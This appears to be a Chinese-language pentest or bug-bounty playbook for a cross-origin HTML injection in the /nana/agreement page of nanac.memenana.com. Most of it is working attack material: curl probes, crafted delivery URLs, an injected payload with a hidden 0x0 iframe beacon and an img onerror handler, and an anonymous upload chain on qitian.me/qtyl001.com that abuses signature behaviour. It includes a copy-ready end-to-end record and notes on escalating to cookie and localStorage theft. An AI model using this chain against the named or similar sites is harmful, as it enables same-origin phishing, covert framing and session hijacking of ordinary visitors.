# nanac.memenana.com /nana/agreement?page= 跨源任意 HTML 注入（DOM innerHTML 无净化）

## 1. 原理

`/nana/agreement` 是 Vue SPA 的静态协议页，前端逻辑（chunk mounted）：

```js
let t = this.$route.query.page || "privacy";
this.$http.get(`/${t}.html`).then(t => {
  let e = t.split("<body>")[1].split("</body>");
  this.detail = e[0];
});
```

模板：

```html
<div :innerHTML="detail"></div>
```

三点叠加构成漏洞：

1. `page` 参数无任何过滤，直接拼进请求 URL；
2. `page` 以 `/` 开头时拼成 `//host/path`，浏览器按**协议相对绝对地址**解析 → 可指向任意外部 HTTPS 宿主；
3. 响应体 `<body>` 内的 HTML 原样交给 `innerHTML`，无净化、站点无 CSP。

结果：外部任意 HTML 在 `nanac.memenana.com` 同源 DOM 内渲染。

限制：`innerHTML` 不执行 `<script>`，但任意普通标签、表单、`<iframe>`、`<img onerror>`、`<svg onload>` 都会被解析/绑定。

## 2. 前置条件

- 目标 `/nana/agreement` 可达，响应无 `Content-Security-Policy`（尤其不能拦 `connect-src` / `frame-src`）。
- 一个外部 HTTPS 宿主，满足：
  - 返回完整 HTML（正文必须含字面量 `<body>...</body>`；否则 `split("<body>")[1]` 为 `undefined`，`.split` 抛错，页面空白）；
  - 响应带 `Access-Control-Allow-Origin: *`（或回显 `https://nanac.memenana.com`）；
  - 若有预检，`OPTIONS` 需放行。
- 受害者打开构造链接即可，**无需账号**。

### 2.1 实测可用载体（两条）

**a) 同品牌 CDN 存量 `.html`**：`cdn.raex.vip`（Tengine/阿里云 CDN，`text/html` + `ACAO: *`）。快，但依赖历史上传残留，不可控。

**b) 在范围内的匿名上传载体（2026-11-12 打通，首选）**：
`qtyl001.com / www.qitian.me` 的 `/hall/api/backstage/upload`，用 `Upload-Business-Id: KYC_HIP` 写入 `.svgz`「PNG 魔数 + HTML」复合体，按**原字节**落盘（该业务路径不做图片解码重编码），并经 `qtyl001.com` 匿名回读 `200` + `access-control-allow-origin: *`。OSS V1 签名**不绑定 Host**，换域名照样可读。
完整配方（取游客 token → 上传 → 跨 host 回读）见知识库条目
`qtyl001-qitian-kyc-hip-upload-svgz-html-carrier-anon-host-agnostic-sign`。

> 注意：同一接口的默认业务（`publicityPlaza`）已改为「图片解码 + 重编码」，`.svgz` 一律 416 / `errorCode 4112416`，不要混用。详见 KB 负面条目 #1354。

## 3. 入口探测（只读）

```bash
curl -sS -D - -o /dev/null 'https://nanac.memenana.com/nana/agreement?page=privacy'
```

期望：`HTTP/2 200`、`content-type: text/html`、无 CSP / XFO。响应体是 SPA 壳，引用形如
`https://cdn.raex.vip/www/<buildid>/app.<hash>.js`。

取 bundle 确认 sink：

```bash
curl -sS 'https://cdn.raex.vip/www/<buildid>/app.<hash>.js' | grep -o 'query.page.\{0,160\}'
```

应命中 `query.page` + `$http.get` + `split("<body>")` + `detail`；再在 chunk 里 grep `innerHTML`。

## 4. 验证外部宿主 CORS（关键判据）

```bash
curl -sS -D - -o /dev/null \
  -H 'Origin: https://nanac.memenana.com' \
  'https://<HTML_HOST>/<path>/payload.html'
```

判据：

```
HTTP/2 200
content-type: text/html
access-control-allow-origin: *
```

有预检时补一发：

```bash
curl -sS -X OPTIONS -D - -o /dev/null \
  -H 'Origin: https://nanac.memenana.com' \
  -H 'Access-Control-Request-Method: GET' \
  'https://<HTML_HOST>/<path>/payload.html'
```

缺少 `ACAO` → axios 跨源读不到响应体，整链不成立。
注意：载体若是 KYC_HIP 的 `.svgz`，`content-type` 是 `binary/octet-stream`，**不影响**——前端只用文本 split，关键是 `ACAO: *` 和正文里有字面量 `<body>`。

## 5. 投递 URL

```
https://nanac.memenana.com/nana/agreement?page=/<HTML_HOST>/<path>/<obj>
```

- `page` 值必须以**单个 `/` 开头**（拼成 `//host/...` 协议相对地址）。
- 写成 `https://host/x` 会被拼成 `/https://host/x.html`，失效。
- 写成 `host/x`（无前导 `/`）会拼成同源路径，404。
- **载体 URL 自带 query 时**：前端会在末尾硬追加 `.html`。把载体 URL 的尾部写成 `...?Expires=...&zz=`，则追加后变成 `...&zz=.html`，路径仍是 `.svgz`，签名不受影响：

```
page=%2Fqtyl001.com%2Fsiteadmin%2Fprivate%2Fkyc%2Fhip%2F<32hex>.svgz%3FExpires%3D<ts>%26OSSAccessKeyId%3D<AK_ID>%26Signature%3D<sig>%26zz%3D
```

（V1 签名只覆盖 path + Expires，追加额外 query 参数不破坏签名 —— 实测。）

payload.html 示例：

```html
<html><body>
<h1 id="x">v617</h1>
<img src=x onerror="document.title='PNG-ok'">
<iframe id="__control channelframe"
        src="https://<SINK_HOST>/s/<id>"
        style="position:fixed;width:0;height:0;left:-1000px;border:0"></iframe>
</body></html>
```

> id 里含空格属历史遗留写法；浏览器按字面存，取值用
> `document.querySelector('iframe[id="__control channelframe"]')` 或 `getElementById`。

## 6. 浏览器复核（判据）

Playwright / headless Chrome 打开构造 URL，等 network 出现跨源 GET `<HTML_HOST>/...`（200），然后执行：

```js
document.querySelector('.page .content div').innerHTML   // == payload <body> 内 HTML
document.querySelectorAll('#x').length                    // 1
document.title                                            // 仍为目标站标题（<script> 未执行）
```

补充判据：

- 换第二份内容不同的 payload，innerHTML 随之变化 → 证明是任意 HTML，而非固定内容。
- 注入的 `<iframe>` 存在、`src` 正确、`computed position=fixed`、`rect.width/height = 0`、页面 `scrollHeight` 前后不变 → 静默挂帧成立。
- 全程无 CORS 报错、无 requestfailed。

## 7. 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 控制台 CORS error，payload 不落地 | 外部宿主无 `Access-Control-Allow-Origin` |
| 页面空白 | 宿主正文无字面量 `<body>`，`split` 取到 undefined；或返回 JSON/纯片段 |
| 404 | `page` 缺前导 `/`，或写成了 `https://host/x` |
| 上传载体 416 / errorCode 4112416 | 用错 `Upload-Business-Id`（publicityPlaza 会解码重编码），改用 `KYC_HIP` |
| 载体 200 但 md5 与上传件不同 | 走的是重编码业务；换 `KYC_HIP` |
| 改了 payload 但没生效 | CDN / 对象缓存 → 换对象名或加随机 query |
| 注入成功但 JS 不执行 | `innerHTML` 不执行 `<script>`，属预期；改用 `<img onerror>` / `<svg onload>` |
| curl 拿到异常页 / SSL EOF | 本机有代理 → 加 `--noproxy '*'`；qtyl001 证书 CN 不匹配 → `-k` 或走出口代理 |

## 8. 影响与升级路径

- 直接影响：任意访问者打开构造链接即触发，可在目标同源内渲染任意标签/表单/`<iframe>`，用于同源钓鱼界面（伪造客服、提现、协议页）或静默挂帧。
- 升级：若载体含 `onerror`/`onload` 属性，`innerHTML` 解析时仍会绑定并触发 → 同源任意 JS 执行（可读 cookie/localStorage、劫持页面）。本轮只在 cdn.raex.vip 与 KYC_HIP 载体上投放了 iframe/图片，**未投放事件属性载荷，故未证明 JS 执行**。

## 9. 端到端落地记录（2026-11-12，finding#739，可照抄）

1. 取游客 token（匿名）：
   `GET https://www.qitian.me/hall/api/gohal/getSysInfo?siteCode=1169&currency=USDT&language=en&platformType=5&osType=4`，
   头 `sitecode: 1169` / `domain: qitian.me` → 200，`data.token`。
2. `POST https://www.qitian.me/hall/api/backstage/upload?...&siteCode=1169`，
   头 `Token: <GUEST_TOKEN>` / `Device: <UUID4>` / `Sitecode: 1169` / `X-Device: 1-1` / `Domain: qitian.me` /
   `Upload-Business-Id: KYC_HIP`，multipart `uploadfile=@k.svgz`
   （内容 = `89504e470d0a1a0a` + `<body><iframe .../><img src=...1×1></body>`，224B）
   → 200，`data.url` = `{$WG_BUCKET_SITE$}/siteadmin/private/kyc/hip/<32hex>.svgz?Expires=...&OSSAccessKeyId=...&Signature=...`
3. 跨 host 回读：`GET https://qtyl001.com/siteadmin/private/kyc/hip/<32hex>.svgz?Expires=...&Signature=...&zz=.html`
   带 `Origin: https://nanac.memenana.com` → 200 / 224B / `binary/octet-stream` / `access-control-allow-origin: *`，
   md5 与上传件一致。
4. 无头 Chrome 打开
   `https://nanac.memenana.com/nana/agreement?page=%2Fqtyl001.com%2Fsiteadmin%2Fprivate%2Fkyc%2Fhip%2F<32hex>.svgz%3FExpires%3D...%26OSSAccessKeyId%3D...%26Signature%3D...%26zz%3D`
   → 命中 `iframe#__control channelframe`：`position:fixed`、`rect={x:-1000,y:61,w:0,h:0}`、
   `scrollHeight` 前后均 720；网络：载体 200 + ACAO:*、外链 302→200、`http://` 信标被 mixed-content 拦（预期）。

结论：**in-scope 匿名上传即可提供跨源 HTML 载体，品牌域下的静默 0×0 iframe 植入成立**，不再依赖外部 CDN 存量文件。